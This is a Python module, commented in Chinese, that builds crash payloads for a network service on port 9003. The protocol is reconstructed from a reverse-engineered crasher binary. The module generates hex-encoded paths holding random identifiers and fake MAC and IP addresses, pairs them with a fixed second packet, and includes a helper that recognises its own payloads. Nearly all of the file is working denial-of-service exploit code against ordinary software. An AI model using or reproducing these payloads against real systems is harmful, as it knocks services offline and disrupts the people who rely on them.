# -*- coding: utf-8 -*-
"""崩溃载荷构造（协议层：纯函数，不碰 socket）。

常量与字段顺序取自 `oseasycrasher.exe` 的数据段/代码段，每个常量后面标了地址，便于以后核对。

一轮载荷的样子::

    /<5 字符>/<同一 5 字符>/2024-12-31 13:32:21//24/0/0/<MAC>/<IP>/

三点容易改错，这里写死并有注释：

1. 前两段是**同一个** 5 字符串（参考程序把同一指针传了两次），不是一个字符重复三次。
2. 第 4 段是 MAC、第 5 段是 IP，顺序不能反。
3. 上线的是十六进制文本本身，不是解码后的二进制：参考程序对整条路径逐字节
   `sprintf("%02x")` 后按 `strlen` 发送，所以 69–75 字节的路径上线成
   138–150 字节 ASCII 文本；第二包同理，是 188 个字符而不是 94 字节。

本层只负责造字节，是否解码由上层决定。
"""
from __future__ import annotations

import random

# ---- 协议常量 ------------------------------------------------------------
# 字符集（0x140003510），62 个，无符号
CHARSET = ("ABCDEFGHIJKLMNOPQRSTUVWXYZ"
           "abcdefghijklmnopqrstuvwxyz"
           "0123456789")
CHARSET_LEN = len(CHARSET)          # 62（对应代码里的除数 0x3e）
SEGMENT_LEN = 5                     # 前两段各 5 个字符

# 第三段是编译期的 __DATE__ " " __TIME__（0x140003550）
BUILD_STAMP = "2024-12-31 13:32:21"

# 0x140003568
TEMPLATE = "/%s/%s/%s//24/0/0/%s/%s/"

# 0x140003380：188 字符，按文本发送，不解码
JPEG_HEX = ("180500002b000000400000000000000008050000ffd8ffe000104a464946"
            "00010101006000600000ffdb004300140e0f120f0d14121112171614181f"
            "33211f1c1c1f3f2d2f25334a414e4d49414846525c766452576f5846486f"
            "ffffffff")
SECOND_PACKET_WIRE = JPEG_HEX.encode("ascii")   # 上线字节：188 个 ASCII

DEFAULT_PORT = 9003          # htons(0x232b)
RECV_BUFFER = 1024           # 对应 recv(s, buf, 0x400, 0)

# 前两段复用同一个串：协议如此，改成三段独立随机会偏离
SECOND_SEGMENT_REUSES_FIRST = True


# ---- 字段生成 ------------------------------------------------------------
def random_fields(rng=None):
    """造一轮伪造字段。

    5 次 `rand() % 62` 取字符，4 次 `rand() % 256` 取 IP 四段，
    6 次 `rand() % 256` 取 MAC 六字节。用 SystemRandom，保证每轮、每次运行都不同。
    """
    rng = rng or random.SystemRandom()
    chars = "".join(rng.choice(CHARSET) for _ in range(SEGMENT_LEN))
    octets = [rng.randrange(256) for _ in range(4)]
    ip = "%d.%d.%d.%d" % tuple(octets)
    mac = ":".join("%02x" % rng.randrange(256) for _ in range(6))
    return {"chars": chars, "ip": ip, "mac": mac}


def render_path(chars, mac, ip, stamp=None):
    """展开路径模板（字段顺序 mac -> ip）。"""
    return TEMPLATE % (chars, chars, stamp or BUILD_STAMP, mac, ip)


def hex_encode(text):
    """逐字节 sprintf("%02x")：69–75 字节路径 -> 138–150 字符。"""
    return text.encode("latin-1").hex()


def build_round(rng=None, stamp=None, fields=None):
    """造一整轮载荷，返回可直接发送的字节与便于展示的中间量。"""
    fields = fields or random_fields(rng)
    path = render_path(fields["chars"], fields["mac"], fields["ip"], stamp=stamp)
    hex_text = hex_encode(path)
    return {
        "chars": fields["chars"],
        "ip": fields["ip"],
        "mac": fields["mac"],
        "path": path,
        "hex_text": hex_text,
        "first_wire": hex_text.encode("ascii"),      # 上线字节（150 字符）
        "second_wire": SECOND_PACKET_WIRE,           # 上线字节（188 字符）
        "path_bytes": len(path),
        "first_bytes": len(hex_text),
        "second_bytes": len(SECOND_PACKET_WIRE),
    }


def describe_round(round_data):
    """一轮载荷的中文说明（给日志用，不含副作用）。"""
    return ("路径 %d 字节：%s\n"
            "上线 %d 字节（十六进制文本）+ 第二包 %d 字节，共 %d 字节"
            % (round_data["path_bytes"], round_data["path"],
               round_data["first_bytes"], round_data["second_bytes"],
               round_data["first_bytes"] + round_data["second_bytes"]))


def sniff(text):
    """反查一段文本是不是本模块造的载荷（调试/校验用）。"""
    text = (text or "").strip()
    if not text:
        return None
    if text == JPEG_HEX:
        return {"kind": "second"}
    if len(text) % 2 or any(c not in "0123456789abcdef" for c in text.lower()):
        return None
    try:
        raw = bytes.fromhex(text).decode("latin-1")
    except (ValueError, UnicodeDecodeError):
        return None
    if raw.startswith("/") and "//24/0/0/" in raw and raw.endswith("/"):
        return {"kind": "first", "path": raw}
    return None
